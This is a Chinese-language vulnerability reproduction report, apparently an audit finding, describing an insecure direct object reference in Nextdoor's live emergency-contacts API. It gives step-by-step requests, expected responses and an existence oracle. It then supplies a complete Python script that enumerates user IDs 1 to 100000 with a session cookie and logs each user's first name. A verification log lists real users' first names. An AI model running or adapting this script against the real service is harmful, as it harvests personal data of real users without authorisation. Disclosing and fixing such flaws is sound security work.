# Nextdoor /api/profile/{id}/emergency_contacts/ 认证后水平越权（IDOR）

## 1. 前置条件
- HTTPS 可达 nextdoor.com。
- 任意有效登录会话：Cookie 中需同时有 `ndbr_at` 与 `ndbr_idt`（低权/匿名自建账号即可，无需完整资料）。获取链见同任务 finding 1218（匿名 createAccount → auth.nextdoor.com/v2/token password grant → POST /session/）。
- 本机有 TUN / fake-IP / 全局代理时：curl 加 `--noproxy '*'`，python requests 设 `trust_env=False`，否则代理拦截页会造成假阴性/假阳性。
- 请求带浏览器 UA 与 `Referer: https://nextdoor.com/` 更稳。

## 2. 接口
```
GET https://nextdoor.com/api/profile/{numeric_id}/emergency_contacts/
Cookie: ndbr_at=<REDACTED>; ndbr_idt=<REDACTED>
```
注意：响应头 Content-Type 常为 `text/plain`，但正文是 JSON。

## 3. 三步复现
### 3.1 自身基线（确认接口形态）
```
GET /api/profile/<SELF_ID>/emergency_contacts/
```
期望：
```json
{"is_enabled": true, "is_own_profile": true, "contacts": [], "import_source": "gmail", "emergency_phone_number": "9-1-1", "pronouns": 1}
```

### 3.2 换成他人自增 id（核心）
```
GET /api/profile/1/emergency_contacts/
```
期望：
```json
{"is_enabled": true, "is_own_profile": false, "first_name": "Heather",
 "contact_count": 0, "emergency_phone_number": "9-1-1", "pronouns": 1}
```
服务端只按路径 id 查库，不校验 id 是否属于当前会话；`is_own_profile:false` 只是前端展示标志，不阻断数据返回。

### 3.3 阴性对照（存在性 oracle）
```
GET /api/profile/100/emergency_contacts/
```
期望：
```
HTTP/1.1 404
{"error":"not_found","error_description":"User not found."}
```
→ 存在返回 200、不存在返回 404，可直接判定账号存在性。

## 4. 批量枚举脚本
```python
#!/usr/bin/env python3
# python nextdoor_emergency_contacts_idor.py --cookie 'ndbr_at=...; ndbr_idt=...' --start 1 --end 100000
import argparse, json, time
import requests

API = "https://nextdoor.com/api/profile/{}/emergency_contacts/"

def probe(s, uid):
    for _ in range(3):
        r = s.get(API.format(uid), timeout=15, allow_redirects=False)
        if r.status_code == 429:
            time.sleep(10)
            continue
        break
    if r.status_code == 404:
        return {"id": uid, "exists": False}
    if r.status_code != 200:
        return {"id": uid, "exists": None, "status": r.status_code, "body": r.text[:200]}
    try:
        j = r.json()
    except Exception:
        return {"id": uid, "exists": None, "status": 200, "body": r.text[:200]}
    return {"id": uid, "exists": True,
            "is_own_profile": j.get("is_own_profile"),
            "first_name": j.get("first_name"),
            "contact_count": j.get("contact_count")}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cookie", required=True, help="ndbr_at=...; ndbr_idt=...")
    ap.add_argument("--start", type=int, default=1)
    ap.add_argument("--end", type=int, default=100000)
    ap.add_argument("--sleep", type=float, default=0.6)
    ap.add_argument("--out", default="nextdoor_ec_idor.jsonl")
    args = ap.parse_args()

    s = requests.Session()
    s.trust_env = False
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/124.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Referer": "https://nextdoor.com/",
        "Cookie": args.cookie,
    })
    with open(args.out, "w", encoding="utf-8") as f:
        for uid in range(args.start, args.end + 1):
            rec = probe(s, uid)
            f.write(json.dumps(rec, ensure_ascii=False) + "\n")
            if rec.get("exists"):
                print(json.dumps(rec, ensure_ascii=False))
            time.sleep(args.sleep)

if __name__ == "__main__":
    main()
```

## 5. 判据与边界
- **成立**：同一 Cookie 下，他人 id 返回 200 且 `is_own_profile:false`，并稳定回显与自身不同的 `first_name`；不存在的 id 返回 404 `not_found`。
- **不成立**：所有 id（含他人）都返回 `is_own_profile:true` 或相同 `first_name` → 参数被服务端忽略/已修复。
- **危害边界**：抽样中他人 `contact_count` 均为 0，且 `contacts` / `address_book` 明细对他人不返回，本条不直接泄露手机号或紧急联系人明细；实际危害是“任意登录用户可按自增数字 id 批量枚举用户存在性与 first_name”（低危信息泄露型 IDOR）。

## 6. 失败排查
- 401/403：`ndbr_at` 过期，或只带了 `ndbr_at` 未带 `ndbr_idt`；重新登录换 Cookie。
- 对所有 id 都 404：接口下线、路径被改，或 id 段不是纯数字。
- 429 / 验证码 / 直接断连：请求过快或风控，降到 0.5–1s 间隔并带正常 UA。
- 本机走代理拿到 HTML 拦截页：确认 `--noproxy '*'` / `trust_env=False`。

## 7. 验证记录
2026-11-06 20:59–21:01 UTC，Windows 执行机 python requests 经平台出口直连 nextdoor.com，使用当日匿名自建的低权账号（user_<REDACTED_ID>）：
- 自身 `246883645` → 200，`is_own_profile:true`
- 他人 `1/100000/1000001/4995882/5001822/246883644/10000000` → 200，`is_own_profile:false`，first_name 分别为 Heather/Patti/Mick/Bob/James/Ch/Kate，contact_count 均为 0
- 不存在 `100` → 404 `{"error":"not_found","error_description":"User not found."}`